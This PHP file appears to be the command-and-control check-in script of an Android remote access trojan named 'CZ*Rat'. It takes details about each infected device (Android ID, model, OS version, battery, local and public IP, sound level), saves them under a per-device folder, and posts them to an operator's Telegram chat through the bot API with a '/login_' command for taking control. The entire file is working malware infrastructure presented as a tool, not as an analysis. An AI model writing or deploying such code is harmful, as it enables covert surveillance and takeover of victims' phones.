<?php
require_once 'config.php';
file_put_contents('kir.txt', "kir");

$required = ['androidId', 'model', 'android', 'battery', 'ip', 'sound']; // فیلدهای ضروری
foreach ($required as $field) {if (!isset($_GET[$field])) {die("Missing parameter: $field");}}

$androidId = trim($_GET['androidId']);
$deviceDir = DATA_DIR . $androidId . '/';

if (!file_exists($deviceDir)) {mkdir($deviceDir, 0755, true);}

$info = "🆔 Android ID: " . $androidId . "\n🖥 Model: " . $_GET['model'] . "\n🪪 Android Version: " . $_GET['android'] . "\n🔋 Battery: " . $_GET['battery'] . "%\n🌍 Local IP: " . $_GET['ip'] . "\n";
$info .= "🌏 Global IP: " . $_SERVER['REMOTE_ADDR'] ?? '127.0.0.1/';
$info .= "\n🔔 Sound Level: " . $_GET['sound'] . "\n🤭 Registered at: " . date('Y-m-d H:i:s') . "\n";

file_put_contents($deviceDir . 'info.txt', $info);

$message = "#New_User\n\n".$info."\n\n/login_".$androidId."\n\n<a href='" . (HOW_ME ?? "#") . "'>🔗 HowME - CZ*Rat</a>";
if (!empty(PARENT_CHAT_ID)) {
    $url = API."sendMessage";
    $postData = ['chat_id' => PARENT_CHAT_ID,'text' => $message,"parse_mode" => "HTML"];
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($postData));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_exec($ch);
    curl_close($ch);
}
echo 'OK';